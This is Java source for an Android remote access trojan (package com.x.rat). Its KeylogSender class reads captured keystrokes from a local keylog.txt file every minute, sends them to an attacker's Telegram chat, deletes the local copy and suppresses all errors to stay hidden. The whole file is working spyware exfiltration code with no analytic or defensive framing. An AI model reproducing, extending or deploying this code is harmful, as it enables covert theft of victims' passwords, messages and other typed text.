package com.x.rat;

import android.content.Context;
import java.io.File;
import java.io.FileInputStream;

public class KeylogSender implements Runnable {
    private final Context ctx;
    private volatile boolean running = true;

    public KeylogSender(Context c) { this.ctx = c; }

    public void stop() { running = false; }

    @Override
    public void run() {
        while (running) {
            try {
                Thread.sleep(60000); // Every 60 seconds
                File f = new File(ctx.getFilesDir(), "keylog.txt");
                if (f.exists() && f.length() > 0) {
                    byte[] buf = new byte[(int) Math.min(f.length(), 200_000)];
                    FileInputStream fis = new FileInputStream(f);
                    int read = fis.read(buf);
                    fis.close();
                    if (read > 0) {
                        String text = new String(buf, 0, read);
                        Telegram.sendText(Long.parseLong(Telegram.CHAT), "[AUTO KEYLOG]\n" + text);
                        f.delete();
                    }
                }
            } catch (Exception ignored) {}
        }
    }
                          }
